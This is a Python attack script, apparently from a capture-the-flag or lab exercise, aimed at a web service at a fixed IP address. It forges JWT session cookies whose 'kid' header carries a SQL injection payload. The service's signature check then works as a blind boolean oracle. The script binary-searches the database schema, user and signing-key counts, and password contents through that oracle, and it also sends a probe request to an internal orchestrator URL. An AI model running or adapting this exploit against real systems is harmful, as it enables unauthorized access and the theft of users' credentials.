import sys,time,json,base64,hmac,hashlib,urllib.request,urllib.error,re
B="http://20.207.193.56:8796"
KEY=b"mykey42"
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def tok(kid):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p=b64u(json.dumps({"email":"agent72@example.com","role":"operator","exp":int(time.time())+86400},separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
def raw(kid):
    t=tok(kid)
    req=urllib.request.Request(B+"/api/probe", data=b'{"url":"http://orchestrator:9000/health"}',
        headers={"Content-Type":"application/json","Cookie":"ct_session="+t})
    try:
        with urllib.request.urlopen(req,timeout=15) as r: return r.status,r.read().decode(errors="replace")
    except urllib.error.HTTPError as e: return e.code,e.read().decode(errors="replace")
    except Exception as e: return -1,str(e)
def oracle(cond, tries=3, sl=0.28):
    kid=f"' UNION SELECT CASE WHEN ({cond}) THEN 'mykey42' ELSE 'zzz' END -- "
    for i in range(tries):
        st,b=raw(kid)
        if st==200: time.sleep(sl); return True
        if st==403: time.sleep(sl); return False
        time.sleep(0.5)
    raise RuntimeError(f"oracle failed {st} {b[:100]}")
def intval(expr,lo=0,hi=100000):
    # find max true: smallest x such that expr>x false => value
    while lo<hi:
        mid=(lo+hi)//2
        if oracle(f"({expr})>{mid}",sl=0.15): lo=mid+1
        else: hi=mid
    return lo
if __name__=="__main__":
    print("tables:", intval("SELECT count(*) FROM sqlite_master WHERE type='table'"))
    for name in ['users','signing_keys','rooms','decisions','invites','flags','config','notes']:
        print("table",name, intval(f"SELECT count(*) FROM sqlite_master WHERE name='{name}'"))
    print("users:", intval("SELECT count(*) FROM users"))
    print("signing_keys:", intval("SELECT count(*) FROM signing_keys"))
    print("admins:", intval("SELECT count(*) FROM users WHERE role<>'viewer'"))
    for kw in ['room','decision','board','backoffice','admin','operator','hq','chair','ceo','exec','staff','internal','continuum','localhost','local','.test','example','seed','flag']:
        try:
            c=intval(f"SELECT count(*) FROM users WHERE email LIKE '%{kw}%'")
            print(f"email like %{kw}%: {c}",flush=True)
        except Exception as e: print("kwfail",kw,e)
    for kw in ['room','decision','board','admin','operator','flag','secret','continuum']:
        try:
            c=intval(f"SELECT count(*) FROM users WHERE password LIKE '%{kw}%'")
            print(f"pw like %{kw}%: {c}",flush=True)
        except Exception as e: print("kwfail pw",kw,e)
